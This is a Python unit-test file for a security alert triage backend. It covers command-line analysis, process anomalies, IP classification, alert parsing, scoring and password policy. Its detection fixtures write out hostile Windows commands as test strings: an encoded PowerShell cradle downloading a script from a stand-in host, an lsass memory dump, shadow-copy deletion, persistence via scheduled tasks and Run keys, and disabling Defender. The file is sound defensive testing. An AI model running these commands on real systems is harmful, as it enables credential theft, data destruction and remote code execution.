"""Unit tests for framework-independent logic: command analysis, IP classification, parser, scoring, policies."""
import base64
import unittest
from datetime import datetime

from backend.authentication.passwords import hash_password, validate_password, verify_password
from backend.correlation.command_analysis import analyze, decode_encoded
from backend.correlation.mitre import split_ids, technique
from backend.correlation.process_tree import exe_path, parent_child_anomaly
from backend.correlation.rules import compute_priority, ind
from backend.errors import ApiError
from backend.models.constants import DONE_STATUSES, STATUSES, TRANSITIONS
from backend.services.alert_parser import apply_severity_rules, derive_category, normalize_alert
from backend.services.report_service import _csv_safe
from backend.services.settings import DEFAULTS, update_settings
from backend.utils import classify_ip, like_escape, parse_ts


def b64(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


class CommandAnalysisTests(unittest.TestCase):
    def test_encoded_command_is_detected_and_decoded_for_reading(self):
        r = analyze("powershell.exe -ExecutionPolicy Bypass -EncodedCommand " + b64("IEX (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')"))
        keys = {f["key"] for f in r["flags"]}
        self.assertTrue({"ps.encoded", "ps.bypass", "ps.iex", "ps.download", "url"} <= keys)
        self.assertIn("DownloadString", r["decoded"])
        self.assertEqual(r["urls"], ["http://x.example/a.ps1"])
        self.assertTrue(r["is_powershell"])

    def test_all_encodedcommand_prefixes_are_recognised(self):
        blob = b64("Write-Output 'hello world'")
        for flag in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "-encodedcomm", "/enc"):
            self.assertIn("ps.encoded", {f["key"] for f in analyze(f"powershell {flag} {blob}")["flags"]}, flag)
        self.assertNotIn("ps.encoded", {f["key"] for f in analyze("powershell -File build.ps1")["flags"]})

    def test_benign_commands_raise_nothing(self):
        for cmd in ("notepad.exe C:\\notes.txt", "ping 10.0.0.1", "", None):
            r = analyze(cmd)
            self.assertEqual(r["flags"], [], cmd)
            self.assertIsNone(r["decoded"])

    def test_high_impact_patterns(self):
        cases = {"procdump64.exe -ma lsass.exe C:\\Windows\\Temp\\l.dmp": "cred.dump", "vssadmin.exe delete shadows /all /quiet": "impact.shadow",
                 'schtasks /create /tn x /tr "C:\\Users\\a\\AppData\\Roaming\\x.exe" /sc onlogon': "persist.schtask",
                 "rundll32.exe C:\\Users\\a\\AppData\\Local\\Temp\\u.dll,Start": "evasion.rundll32", "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x": "persist.runkey",
                 "powershell Set-MpPreference -DisableRealtimeMonitoring $true": "def.tamper"}
        for cmd, key in cases.items():
            self.assertIn(key, {f["key"] for f in analyze(cmd)["flags"]}, cmd)

    def test_decoder_rejects_binary_and_bad_base64(self):
        self.assertIsNone(decode_encoded("!!!notbase64!!!"))
        self.assertIsNone(decode_encoded(base64.b64encode(bytes(range(200, 256)) * 3).decode()))
        self.assertEqual(decode_encoded(b64("whoami")), "whoami")

    def test_parent_child_anomalies_and_exe_path(self):
        self.assertIsNotNone(parent_child_anomaly("WINWORD.EXE", "powershell.exe"))
        self.assertIsNotNone(parent_child_anomaly("psexesvc.exe", "cmd.exe"))
        self.assertIsNotNone(parent_child_anomaly("outlook.exe", "x.exe", r"C:\Users\a\Downloads\x.exe"))
        self.assertIsNone(parent_child_anomaly("explorer.exe", "chrome.exe"))
        self.assertIsNone(parent_child_anomaly("CcmExec.exe", "powershell.exe"))
        self.assertEqual(exe_path(r'"C:\Program Files\App\a.exe" -x'), r"C:\Program Files\App\a.exe")
        self.assertEqual(exe_path("procdump64.exe -ma lsass.exe C:\\Windows\\Temp\\l.dmp"), "procdump64.exe")


class NetworkAndTimeTests(unittest.TestCase):
    def test_ip_classification(self):
        for ip in ("10.1.2.3", "172.16.0.1", "192.168.1.1", "127.0.0.1", "169.254.1.1"):
            c = classify_ip(ip)
            self.assertTrue(c["internal"] and not c["external"], ip)
        for ip in ("8.8.8.8", "203.0.113.50", "198.51.100.23", "192.0.2.10"):       # documentation ranges count as external
            c = classify_ip(ip)
            self.assertTrue(c["external"] and not c["internal"], ip)
        self.assertEqual(classify_ip("10.1.2.3")["tags"], ["Private", "Internal"])
        self.assertEqual(classify_ip("8.8.8.8")["tags"], ["Public", "External"])
        for bad in ("999.1.1.1", "abc", "", "1.2.3"):
            self.assertFalse(classify_ip(bad)["valid"], bad)

    def test_timestamp_parsing_normalises_to_naive_utc(self):
        self.assertEqual(parse_ts("2026-10-02T00:31:22"), datetime(2026, 10, 2, 0, 31, 22))
        self.assertEqual(parse_ts("2026-10-02 00:31:22"), datetime(2026, 10, 2, 0, 31, 22))
        self.assertEqual(parse_ts("2026-10-02T05:31:22+05:00"), datetime(2026, 10, 2, 0, 31, 22))
        self.assertEqual(parse_ts("2026-10-02T00:31:22Z"), datetime(2026, 10, 2, 0, 31, 22))
        self.assertEqual(parse_ts("2026-10-02"), datetime(2026, 10, 2))
        for bad in ("", "yesterday", None):
            with self.assertRaises(ValueError):
                parse_ts(bad)

    def test_like_escape(self):
        self.assertEqual(like_escape("50%_off\\"), "50\\%\\_off\\\\")


class ParserTests(unittest.TestCase):
    def test_normalisation_and_derived_fields(self):
        a, warnings = normalize_alert({"name": "Suspicious PowerShell Activity", "level": "critical", "hostname": "WIN-1",
                                       "cmdline": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc AAAA"})
        self.assertEqual((a["title"], a["severity"], a["host"], a["process"], a["category"]), ("Suspicious PowerShell Activity", "CRITICAL", "WIN-1", "powershell.exe", "Execution"))
        self.assertIn("timestamp missing", warnings[0])

    def test_validation_collects_every_error(self):
        with self.assertRaises(ApiError) as ctx:
            normalize_alert({"severity": "extreme", "source_ip": "1.2.3.999", "timestamp": "nope", "event_id": "x"})
        self.assertEqual(set(ctx.exception.fields), {"title", "severity", "source_ip", "timestamp", "event_id"})
        with self.assertRaises(ApiError):
            normalize_alert(["not", "a", "dict"])

    def test_control_characters_are_stripped(self):
        a, _ = normalize_alert({"title": "Bad\x00 title\x07", "timestamp": "2026-10-02T00:00:00", "severity": "low"})
        self.assertEqual(a["title"], "Bad title")

    def test_severity_rules_only_raise_severity(self):
        rules = [{"field": "command_line", "operator": "contains", "value": "mimikatz", "severity": "CRITICAL"},
                 {"field": "title", "operator": "equals", "value": "DNS", "severity": "LOW"},
                 {"field": "host", "operator": "regex", "value": r"^SRV-", "severity": "HIGH"}]
        self.assertEqual(apply_severity_rules({"severity": "LOW", "command_line": "x MIMIKATZ y"}, rules), "CRITICAL")
        self.assertEqual(apply_severity_rules({"severity": "HIGH", "title": "DNS"}, rules), "HIGH")
        self.assertEqual(apply_severity_rules({"severity": "LOW", "host": "SRV-DC-01"}, rules), "HIGH")
        self.assertEqual(apply_severity_rules({"severity": "LOW", "host": "PC-1"}, rules), "LOW")

    def test_category_keywords(self):
        self.assertEqual(derive_category("Malware Detected"), "Malware")
        self.assertEqual(derive_category("Multiple Failed Logins"), "Authentication")
        self.assertEqual(derive_category("???"), "Other")


class ScoringAndPolicyTests(unittest.TestCase):
    S = {"priority_very_high": 75, "priority_high": 50, "priority_medium": 25}

    def test_priority_accumulates_and_mitigates(self):
        risk = [ind("a", "A", "HIGH", "process", ""), ind("b", "B", "HIGH", "process", ""), ind("c", "C", "MEDIUM", "network", "")]
        base = compute_priority("HIGH", [], self.S)["score"]
        more = compute_priority("HIGH", risk, self.S)["score"]
        mitigated = compute_priority("HIGH", risk + [ind("m", "M", "LOW", "context", "", kind="context", weight=0.5)], self.S)["score"]
        self.assertLess(base, more)
        self.assertLess(mitigated, more)
        self.assertTrue(0 <= base <= more <= 100)
        self.assertEqual(compute_priority("LOW", [], self.S)["label"], "LOW")

    def test_threat_intel_contribution_is_capped(self):
        ti = [ind(f"t{i}", "T", "HIGH", "threat_intel", "", supporting=True, weight=0.2) for i in range(10)]
        capped = compute_priority("LOW", ti, self.S)["score"]
        self.assertLessEqual(capped, 100 * (1 - (1 - 0.05) * (1 - 0.30)) + 1)       # prior 0.05 + capped 0.30

    def test_status_transition_table_is_consistent(self):
        self.assertEqual(set(TRANSITIONS), set(STATUSES))
        for src, targets in TRANSITIONS.items():
            self.assertTrue(set(targets) <= set(STATUSES), src)
        self.assertEqual(TRANSITIONS["CLOSED"], [])
        self.assertTrue(set(DONE_STATUSES) <= set(STATUSES))

    def test_password_policy_and_hashing(self):
        for weak in ("short1!", "alllowercase123!", "NOLOWERCASE123!", "NoDigitsHere!!", "NoSymbols1234Aa", "contains-analyst1-Name1!" ):
            with self.assertRaises(ApiError, msg=weak):
                validate_password(weak, "analyst1")
        validate_password("Str0ng!Passphrase")
        h = hash_password("Str0ng!Passphrase", "pbkdf2:sha256:1000")
        self.assertTrue(verify_password(h, "Str0ng!Passphrase"))
        self.assertFalse(verify_password(h, "wrong"))
        self.assertFalse(verify_password("garbage", "x"))
        self.assertNotEqual(h, hash_password("Str0ng!Passphrase", "pbkdf2:sha256:1000"))      # salted

    def test_mitre_helpers(self):
        self.assertEqual(split_ids("T1059.001, t1027 and T1110"), ["T1059.001", "T1027", "T1110"])
        t = technique("T1059.001")
        self.assertEqual((t["tactic"], t["url"]), ("Execution", "https://attack.mitre.org/techniques/T1059/001/"))
        self.assertEqual(technique("T9999")["name"], "Unknown technique")

    def test_csv_safe(self):
        for bad in ("=1+1", "+cmd", "-2", "@SUM(A1)"):
            self.assertTrue(_csv_safe(bad).startswith("'"))
        self.assertEqual(_csv_safe("normal"), "normal")
        self.assertEqual(_csv_safe(None), "")

    def test_settings_defaults_are_valid(self):
        self.assertEqual(DEFAULTS["window_before_min"], 60)
        with self.assertRaises(ApiError):
            update_settings(None, {"window_before_min": 0})
        with self.assertRaises(ApiError):
            update_settings(None, {"nope": 1})
        with self.assertRaises(ApiError):
            update_settings(None, {"window_before_min": True})


if __name__ == "__main__":
    unittest.main()
